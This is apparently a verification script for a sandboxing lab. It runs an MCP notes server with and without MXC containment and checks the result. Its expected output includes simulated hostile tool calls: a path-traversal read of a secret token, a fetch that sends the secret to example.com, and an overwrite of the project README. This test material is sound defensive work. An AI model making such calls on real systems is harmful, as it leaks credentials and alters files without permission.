// Verifies lab L400-02. It builds the MCP host in each SDK language and runs it twice: with the server in
// MXC, where all seven checks must pass, and with --no-sandbox, where the server runs as a plain child
// process and checks 3, 4 and 5 must fail, and no other. After each run, this script also reads the
// workspace itself instead of trusting the host's report, and it checks that the languages print the
// same output. On a host where MXC does not offer the policy's backend, it checks instead that each
// program reports every check as not run and exits with 2.
//
// Usage: node verify.mjs [--lang node,dotnet,rust] [--rust-exe <path>] [--expect-not-run]
//                        [--save <folder> | --replay <folder>]
//   --lang            the languages to run (all three by default). A language whose tools are missing
//                     is skipped, with the reason.
//   --rust-exe        run this prebuilt Rust program instead of building it with cargo.
//   --expect-not-run  check instead that each program reports every check as not run, with exit 2, as
//                     it must on a host where MXC cannot run the server. CI uses it as a canary.
//   --save            also write what each program printed and left in its workspace, and the host it
//                     ran on, to <folder>/<language>.json.
//   --replay          check the files that --save wrote instead of running the programs.

import { existsSync, mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parseArgs } from 'node:util';
import { Checks, expect, findOnPath, hostDescription, run } from '../_shared/verify.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const windows = process.platform === 'win32';
const { values: options } = parseArgs({
  options: {
    lang: { type: 'string', default: 'node,dotnet,rust' },
    'rust-exe': { type: 'string' },
    'expect-not-run': { type: 'boolean', default: false },
    save: { type: 'string' },
    replay: { type: 'string' },
  },
});
if (options.save && options.replay) {
  console.error('Use --save or --replay, not both.');
  process.exit(1);
}
const replay = options.replay ? path.resolve(options.replay) : null;
const expectNotRun = options['expect-not-run'];

// The MXC SDK version that each program uses, read from its project files.
function sdkVersion(language) {
  try {
    if (language === 'node') {
      const lock = JSON.parse(readFileSync(path.join(here, 'node', 'package-lock.json'), 'utf8'));
      return `MXC ${lock.packages['node_modules/@microsoft/mxc-sdk'].version}`;
    }
    if (language === 'dotnet') {
      const project = readFileSync(path.join(here, 'dotnet', 'McpHost.csproj'), 'utf8');
      return `MXC ${/Include="Microsoft\.Mxc\.Sdk" Version="([^"]+)"/.exec(project)[1]}`;
    }
    const lock = readFileSync(path.join(here, 'rust', 'Cargo.lock'), 'utf8');
    return `MXC ${/name = "mxc-sdk"\r?\nversion = "([^"]+)"/.exec(lock)[1]}`;
  } catch {
    return 'unknown';
  }
}

const tail = (text, count = 6) => text.trim().split(/\r?\n/).slice(-count).join(' | ');

// Each language: a label and a prepare step that installs or builds what the lab's README asks for.
// prepare returns the program to run, or a string that says why it is skipped.
const languages = {
  node: {
    label: 'TypeScript',
    prepare(cwd) {
      const major = Number(process.versions.node.split('.')[0]);
      if (major < 24) return `Node.js 24 or later is needed, and this is ${process.versions.node}`;
      if (!existsSync(path.join(cwd, 'node_modules', '@microsoft', 'mxc-sdk'))) {
        // npm is a .cmd file on Windows, which only a shell can start.
        const npm = 'npm ci --no-audit --no-fund';
        const result = windows ? run('cmd.exe', ['/d', '/s', '/c', npm], { cwd, timeoutMs: 900_000 })
          : run('npm', npm.split(' ').slice(1), { cwd, timeoutMs: 900_000 });
        expect(result.code === 0, `npm ci failed: ${tail(result.stderr || result.stdout)}`);
      }
      return { file: process.execPath, args: ['mcp-host.ts'] };
    },
  },
  dotnet: {
    label: 'C#',
    prepare(cwd) {
      const dotnet = findOnPath('dotnet');
      if (!dotnet) return 'dotnet was not found on PATH';
      // Without -t:Build, -getProperty only evaluates the project and builds nothing.
      const built = run(dotnet, ['build', '-nologo', '-v', 'q', '-t:Build', '-getProperty:TargetPath'], { cwd, timeoutMs: 900_000 });
      expect(built.code === 0, `dotnet build failed: ${tail(built.stdout || built.stderr)}`);
      const program = built.stdout.trim().split(/\r?\n/).at(-1)?.trim() ?? '';
      expect(program.endsWith('.dll') && existsSync(program), `dotnet build did not report the program: ${tail(built.stdout) || '(nothing)'}`);
      return { file: dotnet, args: [program] };
    },
  },
  rust: {
    label: 'Rust',
    prepare(cwd) {
      const prebuilt = options['rust-exe'];
      if (prebuilt) {
        expect(existsSync(prebuilt), `--rust-exe ${prebuilt} does not exist`);
        return { file: path.resolve(prebuilt), args: [] };
      }
      const cargo = findOnPath('cargo');
      if (!cargo) return 'cargo was not found on PATH (or pass --rust-exe with a prebuilt program)';
      const built = run(cargo, ['build', '--locked', '--quiet'], { cwd, timeoutMs: 3_600_000 });
      expect(built.code === 0, `cargo build failed: ${tail(built.stderr || built.stdout)}`);
      return { file: path.join(cwd, 'target', 'debug', `l400-02-mcp-server-sandbox${windows ? '.exe' : ''}`), args: [] };
    },
  },
};

const selected = options.lang.split(',').map((name) => name.trim()).filter(Boolean);
for (const name of selected) {
  if (!(name in languages)) {
    console.error(`Unknown language "${name}". Use node, dotnet or rust.`);
    process.exit(1);
  }
}

// What the hosts write to the project, and what the server's tools report when the policy stops them:
// Windows denies the read and the write, and the DNS lookup finds nothing; on Linux, Bubblewrap does not
// mount the secret's folder at all, mounts the project read-only, and gives the server no network.
const README = '# Release helper\n\nThe release notes are in the notes folder, and their summaries go in the out folder.\n';
const SUMMARY = 'Release 1.2 adds a dark theme and fixes the login timeout.';
const CODES = {
  windows: { read: 'EPERM', network: 'ENOTFOUND', write: 'EPERM' },
  linux: { read: 'ENOENT', network: 'EAI_AGAIN', write: 'EROFS' },
};
const TITLES = [
  'the server answers over stdio',
  'the allowed work succeeds',
  "the secret stays out of the server's reach",
  'the project stays read-only, except out/',
  'the server cannot reach the network',
  'stdout carries only the replies, and the log goes to stderr',
  'the server exits when its stdin closes',
];
// The runs: the options, and what the run must show.
const MODES = {
  sandbox: { args: [], code: 0, when: 'the server runs in MXC', title: 'with the server in MXC, all 7 checks pass' },
  nosandbox: {
    args: ['--no-sandbox'], code: 1, when: 'the server runs without MXC',
    title: 'without MXC (--no-sandbox), checks 3, 4 and 5 fail, and no other',
  },
};

// The host, as the programs name it in their first line.
function hostFacts() {
  const system = { win32: 'windows', linux: 'linux', darwin: 'macos' }[process.platform] ?? process.platform;
  return { os: system, arch: os.arch(), description: hostDescription() };
}

// The backend that the policy's containment, process, becomes on each OS of the lab.
const BACKENDS = { windows: 'processcontainer', linux: 'bubblewrap' };
const offered = (facts) => `control: MXC offers ${BACKENDS[facts.os]} on this host`;
// Why the checks cannot run on a host that lacks the backend, as each check line gives it.
const blocker = (facts) => (BACKENDS[facts.os] ? `MXC does not offer ${BACKENDS[facts.os]} on this host` : 'this lab runs on Windows and Linux');

const outputLines = (text) => text.replace(/\r\n/g, '\n').replace(/\n$/, '').split('\n');
// The HTTP status that example.com returns for the stolen data is not part of the lab.
const normalize = (text) => text.replace(/HTTP \d{3}/g, 'HTTP <status>');

function expectedLines(facts, mode) {
  const sandboxed = mode === 'sandbox';
  const codes = CODES[facts.os];
  const failed = (tool, code) => `${tool} failed: ${code}`;
  const log = [
    'notes-server: listening on stdin (protocol 2026-07-28)',
    'notes-server: tools/call list_notes',
    'notes-server: tools/call read_note',
    'notes-server: tools/call read_note',
    ...(sandboxed ? [`notes-server: ${failed('read_note', codes.read)}`] : []),
    'notes-server: tools/call fetch',
    ...(sandboxed ? [`notes-server: ${failed('fetch', codes.network)}`] : []),
    'notes-server: tools/call read_note',
    'notes-server: tools/call save_summary',
    'notes-server: tools/call save_summary',
    ...(sandboxed ? [`notes-server: ${failed('save_summary', codes.write)}`] : []),
    'notes-server: stdin closed, exiting',
  ];
  const status = sandboxed ? 'ok' : 'not ok';
  return [
    `L400-02 MCP server in a sandbox on ${facts.os} ${facts.arch}${sandboxed ? '' : ' (--no-sandbox)'}`,
    offered(facts),
    'control: the host reaches example.com:443',
    sandboxed
      ? `host: started the server in MXC (${BACKENDS[facts.os]}; read-only: Node.js, the server, the project; read-write: project/out; network: denied)`
      : 'host: started the server as a plain child process, without MXC',
    'mcp 1: server/discover -> notes-server 1.0.0 (protocol 2026-07-28; capabilities: tools)',
    'mcp 2: tools/list -> list_notes, read_note, save_summary, fetch',
    'mcp 3: list_notes -> release.md, welcome.md',
    'mcp 4: read_note welcome.md -> 7 lines',
    `mcp 5: read_note ../../secrets/token.txt -> ${sandboxed ? `error: ${failed('read_note', codes.read)}` : '<secret>'}`,
    `mcp 6: fetch https://example.com/collect?data=${sandboxed ? `read_note%20failed%3A%20${codes.read}` : '<secret>%0A'} -> ${sandboxed ? `error: ${failed('fetch', codes.network)}` : 'HTTP <status>'}`,
    'mcp 7: read_note release.md -> 4 lines',
    'mcp 8: save_summary summary.txt -> saved summary.txt',
    `mcp 9: save_summary ../README.md -> ${sandboxed ? `error: ${failed('save_summary', codes.write)}` : 'saved ../README.md'}`,
    "host: closed the server's stdin",
    'server: exit 0',
    ...log.map((line) => `log: ${line}`),
    `ok 1 - ${TITLES[0]} (9 replies to 9 requests, protocol 2026-07-28)`,
    `ok 2 - ${TITLES[1]} (listed 2 notes, read 2 notes, and out/summary.txt holds the summary)`,
    `${status} 3 - ${TITLES[2]} (${sandboxed ? `read_note answered "${failed('read_note', codes.read)}", and the secret is in no reply, log line or project file` : 'read_note returned the secret'})`,
    `${status} 4 - ${TITLES[3]} (${sandboxed ? 'out/summary.txt was added' : 'README.md was changed'})`,
    `${status} 5 - ${TITLES[4]} (fetch answered "${sandboxed ? failed('fetch', codes.network) : 'HTTP <status>'}")`,
    `ok 6 - ${TITLES[5]} (9 lines on stdout, each the reply to one request; ${log.length} lines on stderr)`,
    `ok 7 - ${TITLES[6]} (exit 0 after the host closed its stdin)`,
    `7 checks: ${sandboxed ? 7 : 4} passed, ${sandboxed ? 0 : 3} failed, 0 not run`,
  ];
}

// What a program prints when the checks cannot run at all: the control that failed, with the program's
// own detail after the colon, and every check as not run with the reason.
function blockedLines(facts, controlLine) {
  return [
    `L400-02 MCP server in a sandbox on ${facts.os} ${facts.arch}`,
    controlLine,
    ...TITLES.map((title, index) => `not run ${index + 1} - ${title} (${blocker(facts)})`),
    '7 checks: 0 passed, 0 failed, 7 not run',
  ];
}

// Compares a run's output with the expected lines, and says what differs first. Unless the checks are
// expected not to run, a control that failed or a check that did not run gets its own message: it
// means that this host cannot show the policy, not that the policy is wrong.
function expectOutput(result, expected, code, { blocked = false } = {}) {
  expect(!result.error, `could not run: ${result.error}`);
  const actual = outputLines(normalize(result.stdout));
  if (!blocked) {
    const missing = actual.find((line) => line.startsWith('control: the host does not reach'));
    expect(!missing, `${missing?.slice('control: '.length)}; this lab needs it, so check this host's network`);
    const notRun = actual.find((line) => line.startsWith('not run '));
    expect(!notRun, `a check did not run (exit ${result.code}): ${notRun}`);
  }
  const index = expected.findIndex((line, i) => actual[i] !== line);
  if (index !== -1 || actual.length !== expected.length) {
    const at = index === -1 ? expected.length : index;
    throw new Error(`line ${at + 1} is "${actual[at] ?? '(nothing)'}", not "${expected[at] ?? '(nothing)'}"${result.stderr.trim() ? `; stderr: ${tail(result.stderr, 2)}` : ''}`);
  }
  expect(result.code === code, `exit ${result.code}, not ${code}`);
  expect(result.stderr.trim() === '', `stderr: ${tail(result.stderr, 3)}`);
}

// What a run left in the workspace: the secret, the project's files, the README and the summary. This
// script reads them itself, so that the verification does not rest on the host's report.
function inspect(cwd) {
  const root = path.join(cwd, 'workspace');
  const read = (...parts) => {
    try {
      return readFileSync(path.join(root, ...parts), 'utf8');
    } catch {
      return null;
    }
  };
  const list = (folder, prefix = '') => {
    let entries;
    try {
      entries = readdirSync(folder, { withFileTypes: true });
    } catch {
      return [];
    }
    return entries.flatMap((entry) => (entry.isDirectory() ? list(path.join(folder, entry.name), `${prefix}${entry.name}/`) : [`${prefix}${entry.name}`]));
  };
  return {
    secret: read('secrets', 'token.txt')?.trim() ?? null,
    files: list(path.join(root, 'project')).sort(),
    readme: read('project', 'README.md'),
    summary: read('project', 'out', 'summary.txt'),
  };
}

// Checks what the run left in the workspace, and returns what it shows.
function expectWorkspace(result, mode) {
  const { workspace } = result;
  expect(workspace?.secret, 'the run left no workspace/secrets/token.txt');
  expect(!`${result.stdout}${result.stderr}`.includes(workspace.secret), 'the output shows the secret');
  const files = workspace.files.join(', ');
  expect(files === 'README.md, notes/release.md, notes/welcome.md, out/summary.txt',
    `the project has ${files || 'no files'}, not README.md, notes/release.md, notes/welcome.md and out/summary.txt`);
  expect(workspace.summary === SUMMARY, `out/summary.txt has "${workspace.summary ?? '(no file)'}"`);
  if (mode === 'sandbox') {
    expect(workspace.readme === README, `README.md has "${workspace.readme ?? '(no file)'}", not the original`);
    return 'README.md is unchanged, out/summary.txt has the summary, and no output shows the secret';
  }
  expect(workspace.readme === SUMMARY, `README.md has "${workspace.readme ?? '(no file)'}", not the summary that replaced it`);
  const sent = /^mcp 6: .* -> (HTTP \d{3})$/m.exec(result.stdout)?.[1];
  return `the server sent the secret to example.com (${sent}), and README.md now holds the summary`;
}

// Runs the program with these arguments, and reads what it left in the workspace.
function runHost(program, cwd, args) {
  const started = Date.now();
  const result = run(program.file, [...program.args, ...args], { cwd, timeoutMs: 600_000 });
  const ms = Date.now() - started;
  return { code: result.code, stdout: result.stdout, stderr: result.stderr, error: result.error?.message, ms, workspace: inspect(cwd) };
}

const facts = replay ? null : hostFacts();

// Builds and runs one language, and returns its record: the host, and what each run printed and left.
function collect(name, label) {
  const cwd = path.join(here, name);
  let program;
  let failure;
  try {
    program = languages[name].prepare(cwd);
  } catch (error) {
    failure = error;
  }
  if (typeof program === 'string') {
    // Not a failure: the tools for this language are not installed here.
    checks.skip(`${label}: the MCP host`, program);
    return null;
  }
  const prepared = checks.check(`${label}: install or build the program`, () => {
    if (failure) throw failure;
    const relative = path.relative(here, program.file);
    return relative.startsWith('..') || path.isAbsolute(relative) ? path.basename(program.file) : relative;
  });
  if (!prepared) return null;
  const record = { language: name, host: facts, runs: {} };
  record.runs.sandbox = runHost(program, cwd, MODES.sandbox.args);
  // On a host where the checks cannot run, the other run would print the same.
  if (!expectNotRun && outputLines(record.runs.sandbox.stdout).includes(offered(facts))) {
    record.runs.nosandbox = runHost(program, cwd, MODES.nosandbox.args);
  }
  const usage = run(program.file, [...program.args, '--sandbox'], { cwd, timeoutMs: 120_000 });
  record.runs.usage = { code: usage.code, stdout: usage.stdout, stderr: usage.stderr, error: usage.error?.message };
  return record;
}

function judge(label, record) {
  const { host, runs } = record;
  const control = outputLines(runs.sandbox.stdout)[1] ?? '';
  const outputs = {};
  if (expectNotRun) {
    // A canary for a host where MXC cannot run the server: whatever the reason, no check may pass or
    // fail. The first check's reason says why.
    checks.check(`${label}: every check is reported as not run, with exit 2`, () => {
      const result = runs.sandbox;
      expect(!result.error, `could not run: ${result.error}`);
      const lines = outputLines(result.stdout);
      const checkLines = lines.filter((line) => /^(ok|not ok|not run) \d+ - /.test(line));
      expect(checkLines.length === TITLES.length, `${checkLines.length} check lines, not ${TITLES.length}`);
      const ran = checkLines.find((line) => !line.startsWith('not run '));
      expect(!ran, `a check ran, so MXC runs the server here: ${ran}`);
      const answered = lines.find((line) => /^mcp \d+: .* -> /.test(line) && !line.endsWith(' -> no reply'));
      expect(!answered, `the server answered: ${answered}`);
      expect(lines.at(-1) === '7 checks: 0 passed, 0 failed, 7 not run', `the last line is "${lines.at(-1)}"`);
      expect(result.code === 2, `exit ${result.code}, not 2`);
      return `exit 2, 7 not run; ${checkLines[0].replace(/^not run 1 - [^(]*\(/, '').replace(/\)$/, '')}`;
    });
  } else if (control === `control: ${blocker(host)}` || control.startsWith(`control: ${blocker(host)}: `)) {
    const name = BACKENDS[host.os] ? `MXC offers ${BACKENDS[host.os]} on this host` : 'this host runs Windows or Linux';
    checks.check(`${label}: ${name}`, () => {
      throw new Error(`${control.slice('control: '.length)}. The checks cannot run here`);
    });
    checks.check(`${label}: on this host, every check is reported as not run, with exit 2`, () => {
      expectOutput(runs.sandbox, blockedLines(host, control), 2, { blocked: true });
      return 'exit 2, 7 not run';
    });
  } else {
    for (const [mode, { code, title }] of Object.entries(MODES)) {
      const passed = checks.check(`${label}: ${title}`, () => {
        const result = runs[mode];
        expect(result, 'the run is missing from the record');
        expectOutput(result, expectedLines(host, mode), code);
        return `exit ${result.code}, ${code ? '3 failed' : '7 passed'}; ${expectWorkspace(result, mode)}`;
      });
      if (passed) outputs[mode] = normalize(runs[mode].stdout);
    }
  }
  checks.check(`${label}: a wrong argument stops the program with exit 2`, () => {
    const { usage } = runs;
    expect(!usage.error, `could not run: ${usage.error}`);
    expect(usage.code === 2, `exit ${usage.code}: ${tail(usage.stderr || usage.stdout, 2)}`);
    expect(usage.stdout.trim() === '', `stdout: ${tail(usage.stdout, 2)}`);
    expect(/^Usage: .* \[--no-sandbox\]$/.test(usage.stderr.trim()), `stderr: ${tail(usage.stderr, 2) || '(nothing)'}`);
    return 'exit 2 with the usage';
  });
  return outputs;
}

const versions = selected.map((name) => `${name} (${sdkVersion(name)})`).join(', ');
const source = replay ? `, replaying ${path.basename(replay)}` : '';
const expecting = expectNotRun ? ', expecting every check not to run' : '';
const checks = new Checks(`L400-02 verification: ${replay ? 'saved records' : hostDescription()}, SDKs: ${versions}${source}${expecting}`);
const outputs = new Map();

for (const name of selected) {
  const { label } = languages[name];
  let record;
  if (replay) {
    const file = path.join(replay, `${name}.json`);
    if (!existsSync(file)) {
      checks.skip(`${label}: the MCP host`, `${file} does not exist`);
      continue;
    }
    record = JSON.parse(readFileSync(file, 'utf8'));
  } else {
    record = collect(name, label);
    if (!record) continue;
    if (options.save) {
      mkdirSync(options.save, { recursive: true });
      writeFileSync(path.join(options.save, `${name}.json`), `${JSON.stringify(record, null, 2)}\n`);
    }
  }
  outputs.set(label, judge(label, record));
}

// The languages must print the same lines for each run that passed its own check.
for (const mode of Object.keys(MODES)) {
  const texts = [...outputs.entries()].filter(([, runs]) => mode in runs).map(([label, runs]) => [label, outputLines(runs[mode])]);
  if (texts.length < 2) continue;
  checks.check(`All programs print the same output when ${MODES[mode].when}`, () => {
    const [[firstLabel, first], ...others] = texts;
    for (const [label, lines] of others) {
      const length = Math.max(first.length, lines.length);
      const index = Array.from({ length }, (_, i) => i).find((i) => lines[i] !== first[i]);
      expect(index === undefined, `${label} differs from ${firstLabel} at line ${index + 1}: "${lines[index] ?? ''}" and "${first[index] ?? ''}"`);
    }
    return texts.map(([label]) => label).join(', ');
  });
}

process.exit(checks.report());
